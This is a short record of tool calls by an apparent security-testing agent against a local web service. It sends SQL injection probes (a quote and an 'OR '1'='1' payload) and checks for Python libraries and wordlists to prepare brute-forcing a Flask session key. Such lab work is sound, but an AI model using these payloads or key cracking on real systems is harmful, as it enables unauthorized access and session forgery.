# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_quote","params":{"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/password/test%27"},"reason":"单引号注入探针，观察 500 或异常","tool_name":"do_http_request"},{"identifier":"sqli_or","params":{"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/password/test%27%20OR%20%271%27%3D%271"},"reason":"布尔注入探针","tool_name":"do_http_request"},{"identifier":"check_py_libs","params":{"accepted-exit-codes":"0,1","command":"python3 -c \"import flask,itsdangerous;print('flask',flask.__version__);print('itsdangerous',itsdangerous.__version__)\" 2\u003e\u00261; python3 -c \"import jwt;print('pyjwt',jwt.__version__)\" 2\u003e\u00261; ls /usr/share/wordlists 2\u003e\u00261 | head -20","timeout":20},"reason":"检查本地 Python 库与字典可用性，为 session 密钥爆破准备","tool_name":"bash"}],"identifier":"sqli_probe_and_env_check"}
```

